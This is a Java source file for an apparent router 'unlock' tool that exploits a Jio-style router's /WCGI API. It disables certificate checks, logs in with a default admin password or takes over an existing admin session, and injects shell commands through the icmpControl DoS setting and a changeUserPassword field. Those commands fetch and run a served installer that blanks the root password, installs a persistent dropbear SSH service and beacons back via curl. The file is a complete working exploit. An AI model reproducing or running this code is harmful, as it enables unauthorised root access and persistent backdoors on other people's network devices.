package com.mineogo.jidutool;

import org.json.JSONObject;

import javax.net.ssl.HttpsURLConnection;
import javax.net.ssl.SSLContext;
import javax.net.ssl.TrustManager;
import javax.net.ssl.X509TrustManager;
import java.io.ByteArrayOutputStream;
import java.net.HttpURLConnection;
import java.io.IOException;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.DatagramSocket;
import java.net.InetAddress;
import java.net.InetSocketAddress;
import java.net.ServerSocket;
import java.net.Socket;
import java.net.URL;
import java.net.URI;
import java.nio.charset.StandardCharsets;
import java.security.SecureRandom;
import java.util.Locale;

public class Rig {
    public interface Sink {
        void line(String text);
    }

    public String base;
    public String host;
    public String pass;
    public String token;
    public String cookie;
    public Sink sink;
    public volatile String beacon;
    public volatile boolean fetched;

    public Rig(String b, String p, Sink s) throws Exception {
        if (b == null || b.trim().isEmpty()) {
            b = "https://192.168.31.1";
        }
        if (p == null || p.isEmpty()) {
            p = "Jiocentrum";
        }
        base = b.trim().endsWith("/") ? b.trim().substring(0, b.trim().length() - 1) : b.trim();
        if (base.startsWith("http://")) {
            base = "https://" + base.substring(7);
        } else if (!base.startsWith("https://")) {
            base = "https://" + base;
        }
        URI u = new URI(base);
        host = u.getHost();
        if (host == null || host.isEmpty()) {
            throw new IOException("bad router url");
        }
        pass = p;
        sink = s;
        SSLContext ctx = SSLContext.getInstance("TLS");
        ctx.init(null, new TrustManager[]{new X509TrustManager() {
            public void checkClientTrusted(java.security.cert.X509Certificate[] c, String a) {
            }

            public void checkServerTrusted(java.security.cert.X509Certificate[] c, String a) {
            }

            public java.security.cert.X509Certificate[] getAcceptedIssuers() {
                return new java.security.cert.X509Certificate[0];
            }
        }}, new SecureRandom());
        HttpsURLConnection.setDefaultSSLSocketFactory(ctx.getSocketFactory());
        HttpsURLConnection.setDefaultHostnameVerifier((h, session) -> true);
    }

    public static boolean ok(JSONObject r) {
        if (r == null) {
            return false;
        }
        if ("OK".equals(r.optString("status"))) {
            return true;
        }
        if (r.optString("code").startsWith("OK_")) {
            return true;
        }
        return false;
    }

    private static String drain(InputStream in) throws IOException {
        if (in == null) {
            return "";
        }
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        byte[] buf = new byte[4096];
        int n;
        while ((n = in.read(buf)) > 0) {
            out.write(buf, 0, n);
        }
        in.close();
        return new String(out.toByteArray(), StandardCharsets.UTF_8);
    }

    public JSONObject call(String method, JSONObject params) throws Exception {
        HttpURLConnection conn = (HttpURLConnection) new URL(base + "/WCGI").openConnection();
        conn.setRequestMethod("POST");
        conn.setConnectTimeout(9000);
        conn.setReadTimeout(16000);
        conn.setDoOutput(true);
        conn.setRequestProperty("Content-Type", "application/json");
        conn.setRequestProperty("Connection", "close");
        if (token != null && token.length() > 0) {
            conn.setRequestProperty("Authorization", "Bearer " + token);
        } else if (token == null) {
            sink.line("  [auth] bearer not set yet");
        }
        if (cookie != null && cookie.length() > 0) {
            conn.setRequestProperty("Cookie", "sysauth=" + cookie);
        }
        JSONObject req = new JSONObject();
        req.put("id", String.format(Locale.ROOT, "%08x", new SecureRandom().nextInt()));
        req.put("method", method);
        if (params != null) {
            req.put("params", params);
        } else {
            req.put("params", new JSONObject());
        }
        OutputStream os = conn.getOutputStream();
        os.write(req.toString().getBytes(StandardCharsets.UTF_8));
        os.flush();
        os.close();
        String rawCookie = conn.getHeaderField("Set-Cookie");
        if (rawCookie != null && rawCookie.contains("sysauth=")) {
            int start = rawCookie.indexOf("sysauth=") + 8;
            int end = rawCookie.indexOf(';', start);
            cookie = end > start ? rawCookie.substring(start, end) : rawCookie.substring(start);
        }
        InputStream in = conn.getResponseCode() < 400 ? conn.getInputStream() : conn.getErrorStream();
        String text = drain(in);
        if (text.trim().isEmpty()) {
            throw new IOException(method + " returned an empty reply");
        }
        sink.line("  << " + method + " :: " + text.substring(0, Math.min(text.length(), 240)));
        return new JSONObject(text);
    }

    public void connect() throws Exception {
        call("preLogin", null);
        JSONObject reply = call("login", new JSONObject().put("username", "admin").put("password", pass));
        String code = reply.optString("code");
        JSONObject post = null;
        if (ok(reply)) {
            JSONObject res = reply.optJSONObject("results");
            String tok = res == null ? "" : res.optString("token", "");
            if (tok.contains("-")) {
                String[] halves = tok.split("-", 2);
                token = halves[0];
                cookie = halves[1];
            } else if (tok.length() > 0) {
                token = tok;
            }
        } else if ("ERR_LOGIN_DUPLICATE_ADMIN".equals(code)) {
            sink.line("  [auth] taking over sitting admin session");
            JSONObject held = reply.optJSONObject("results");
            if (held == null || held.optString("token", "").isEmpty() || held.optString("loggedId", "").isEmpty()) {
                throw new IOException("admin session held: " + code);
            }
            String heldTok = held.optString("token");
            if (heldTok.contains("-")) {
                String[] halves = heldTok.split("-", 2);
                token = halves[0];
                cookie = halves[1];
            } else {
                token = heldTok;
            }
            JSONObject takeover = new JSONObject()
                    .put("loggedId", held.optString("loggedId"))
                    .put("authHeader", "Bearer " + token);
            post = call("postLogin", takeover);
        } else {
            throw new IOException("login failed: " + code + " " + reply.optString("message"));
        }
        if (token == null || token.isEmpty()) {
            throw new IOException("login gave no session token");
        }
        if (post == null) {
            post = call("postLogin", null);
        }
        if ("ERR_POSTLOGIN_FACTORY_RESET".equals(post.optString("code"))) {
            throw new IOException("factory wizard not completed");
        }
        if (!ok(post)) {
            throw new IOException("postLogin failed: " + post.optString("code"));
        }
        sink.line("  [auth] session ready");
    }

    public String localIp() throws Exception {
        DatagramSocket probe = new DatagramSocket();
        try {
            probe.connect(InetAddress.getByName(host), 80);
            return probe.getLocalAddress().getHostAddress();
        } finally {
            probe.close();
        }
    }

    public static boolean portOpen(String h, int port) {
        Socket s = new Socket();
        try {
            s.connect(new InetSocketAddress(h, port), 1200);
            return true;
        } catch (Exception e) {
            return false;
        } finally {
            try {
                s.close();
            } catch (Exception e2) {
            }
        }
    }

    public String installer(String cb) {
        String script = """
                #!/bin/sh
                passwd -d root
                cat > /etc/init.d/idu-ssh <<'INIT'
                #!/bin/sh /etc/rc.common
                START=99
                STOP=01
                start() { passwd -d root; dropbear -B -R -p 0.0.0.0:22 >/dev/null 2>&1 || dropbear -R -p 0.0.0.0:22 >/dev/null 2>&1; return 0; }
                stop()  { killall dropbear >/dev/null 2>&1; return 0; }
                reload() { start; }
                INIT
                chmod +x /etc/init.d/idu-ssh
                ln -sf ../init.d/idu-ssh /etc/rc.d/S99idu-ssh
                ln -sf ../init.d/idu-ssh /etc/rc.d/K01idu-ssh
                dropbear -B -R -p 0.0.0.0:22 >/dev/null 2>&1 || dropbear -R -p 0.0.0.0:22 >/dev/null 2>&1
                { echo "id: $(id)"; echo "sshd: $(netstat -lnt 2>/dev/null | grep -c ':22')"; } | curl -s -X POST --data-binary @- http://__CB__/beacon 2>&1
                echo installed
                """;
        return script.replace("__CB__", cb);
    }

    public ServerSocket serve(int port, String script) throws Exception {
        final ServerSocket ss = new ServerSocket(port);
        Thread t = new Thread(() -> {
            while (!ss.isClosed()) {
                Socket s = null;
                try {
                    s = ss.accept();
                    s.setSoTimeout(5000);
                    InputStream in = s.getInputStream();
                    ByteArrayOutputStream head = new ByteArrayOutputStream();
                    int prev = 0;
                    int cur = 0;
                    while (!(prev == '\r' && cur == '\n') || head.size() < 4) {
                        int b = in.read();
                        if (b < 0) {
                            break;
                        }
                        head.write(b);
                        if (head.size() > 16000) {
                            break;
                        }
                        prev = cur;
                        cur = b;
                        if (head.size() >= 4) {
                            byte[] arr = head.toByteArray();
                            int len = arr.length;
                            if (arr[len - 4] == '\r' && arr[len - 3] == '\n' && arr[len - 2] == '\r' && arr[len - 1] == '\n') {
                                break;
                            }
                        }
                    }
                    String headers = new String(head.toByteArray(), StandardCharsets.UTF_8);
                    String[] lines = headers.split("\r\n");
                    String first = lines.length > 0 ? lines[0] : "";
                    int contentLength = 0;
                    for (int i = 1; i < lines.length; i = i + 1) {
                        if (lines[i].toLowerCase(Locale.ROOT).startsWith("content-length:")) {
                            contentLength = Integer.parseInt(lines[i].split(":", 2)[1].trim());
                        }
                    }
                    ByteArrayOutputStream body = new ByteArrayOutputStream();
                    for (int i = 0; i < contentLength; i = i + 1) {
                        int b = in.read();
                        if (b < 0) {
                            break;
                        }
                        body.write(b);
                    }
                    OutputStream out = s.getOutputStream();
                    if (first.startsWith("GET")) {
                        fetched = true;
                        sink.line("  [callback] installer fetched by " + s.getInetAddress().getHostAddress());
                        byte[] payload = script.getBytes(StandardCharsets.UTF_8);
                        out.write(("HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nContent-Length: "
                                + payload.length + "\r\nConnection: close\r\n\r\n").getBytes(StandardCharsets.UTF_8));
                        out.write(payload);
                        out.flush();
                    } else if (first.startsWith("POST")) {
                        beacon = new String(body.toByteArray(), StandardCharsets.UTF_8);
                        sink.line("  [beacon] " + beacon.replace("\n", " | ").trim());
                        out.write("HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok"
                                .getBytes(StandardCharsets.UTF_8));
                        out.flush();
                    }
                    out.close();
                } catch (Exception e) {
                    if (!ss.isClosed()) {
                        sink.line("  [callback] " + e);
                    }
                } finally {
                    if (s != null) {
                        try {
                            s.close();
                        } catch (Exception e3) {
                        }
                    }
                }
            }
        });
        t.setDaemon(true);
        t.start();
        return ss;
    }

    private static String salt() {
        String letters = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789";
        SecureRandom r = new SecureRandom();
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < 3; i = i + 1) {
            sb.append(letters.charAt(r.nextInt(letters.length())));
        }
        return sb.toString();
    }

    private void waitForSsh(int seconds) throws Exception {
        for (int i = 0; i < seconds; i = i + 1) {
            if (portOpen(host, 22)) {
                return;
            }
            if (beacon != null && i > 2 && portOpen(host, 22)) {
                return;
            }
            Thread.sleep(1000);
        }
    }

    public boolean unlock() {
        ServerSocket server = null;
        try {
            String ip = localIp();
            sink.line("[01] local address " + ip);
            String cb = ip + ":8080";
            server = serve(8080, installer(cb));
            sink.line("[02] callback listening on http://" + cb + "/");
            connect();

            sink.line("[03] probing getDosPreventions");
            JSONObject dos = call("getDosPreventions", null);
            JSONObject before = dos.optJSONObject("results");
            String payload = "1 -j RETURN; curl -s http://" + cb + ">/a; sh /a ; #";
            JSONObject restore = new JSONObject();
            if (before != null) {
                if ("1".equals(String.valueOf(before.opt("synPacketStatus")))
                        || "true".equals(String.valueOf(before.opt("synPacketStatus")))) {
                    restore.put("synPacketStatus", "1");
                    restore.put("synPackets", before.optString("synPackets", "128"));
                }
                if ("1".equals(String.valueOf(before.opt("udpConnectionStatus")))
                        || "true".equals(String.valueOf(before.opt("udpConnectionStatus")))) {
                    restore.put("udpConnectionStatus", "1");
                    restore.put("udpConnection", before.optString("udpConnection", "64"));
                }
                if ("1".equals(String.valueOf(before.opt("icmpPingStatus")))
                        || "true".equals(String.valueOf(before.opt("icmpPingStatus")))) {
                    restore.put("icmpPingStatus", "1");
                    restore.put("icmpPing", before.optString("icmpPing", "20"));
                }
                if ("1".equals(String.valueOf(before.opt("icmpControlStatus")))
                        || "true".equals(String.valueOf(before.opt("icmpControlStatus")))) {
                    restore.put("icmpControlStatus", "1");
                    restore.put("icmpControl", before.optString("icmpControl", "20"));
                }
            }
            try {
                JSONObject hit = call("setDosPreventions", new JSONObject()
                        .put("icmpControlStatus", "1")
                        .put("icmpControl", payload));
                if (!ok(hit)) {
                    sink.line("[04] icmpControl refused: " + hit.optString("code"));
                } else {
                    sink.line("[04] icmpControl payload sent (" + payload.length() + " chars)");
                }
            } finally {
                JSONObject putBack = call("setDosPreventions", restore);
                if (ok(putBack)) {
                    sink.line("[05] DoS settings restored");
                } else {
                    sink.line("[05] WARN restore failed " + putBack.optString("code"));
                }
            }
            sink.line("[06] waiting for dropbear on " + host + ":22");
            waitForSsh(25);
            if (portOpen(host, 22)) {
                sink.line("[07] SSH ONLINE");
                return true;
            }
            sink.line("[08] trying changeUserPassword direct bootstrap");
            JSONObject users;
            try {
                users = call("getUsers", null);
            } catch (java.net.ProtocolException pe) {
                sink.line("[08] router returned invalid HTTP status (" + pe.getMessage() + "), checking SSH directly");
                waitForSsh(10);
                if (portOpen(host, 22)) {
                    sink.line("[09] SSH ONLINE");
                    return true;
                }
                throw pe;
            }
            Object list = users.optJSONObject("results") != null
                    ? users.optJSONObject("results").opt("results")
                    : users.opt("results");
            if (list instanceof org.json.JSONArray) {
                org.json.JSONArray arr = (org.json.JSONArray) list;
                for (int i = 0; i < arr.length(); i = i + 1) {
                    JSONObject rec = arr.optJSONObject(i);
                    if (rec == null) {
                        continue;
                    }
                    if (!"2".equals(String.valueOf(rec.opt("userType")))) {
                        continue;
                    }
                    String rid = rec.optString("recordId");
                    String p1 = salt() + "$(passwd${IFS}-d${IFS}root)";
                    JSONObject r1 = call("changeUserPassword", new JSONObject()
                            .put("recordId", rid).put("password", p1)
                            .put("changePassword", "1").put("userType", "2"));
                    sink.line("[09] payload 1 :: " + ok(r1) + " (" + p1.length() + " chars)");
                    Thread.sleep(1500);
                    String p2 = salt() + "$(dropbear${IFS}-p${IFS}22)";
                    JSONObject r2 = call("changeUserPassword", new JSONObject()
                            .put("recordId", rid).put("password", p2)
                            .put("changePassword", "1").put("userType", "2"));
                    sink.line("[10] payload 2 :: " + ok(r2) + " (" + p2.length() + " chars)");
                }
            }
            waitForSsh(20);
            if (portOpen(host, 22)) {
                sink.line("[11] SSH ONLINE via password route");
                return true;
            }
            sink.line("[!!] no SSH listener after both routes");
            return false;
        } catch (Exception e) {
            sink.line("[!!] " + e);
            return false;
        } finally {
            if (server != null) {
                try {
                    server.close();
                } catch (Exception e4) {
                }
            }
        }
    }
}
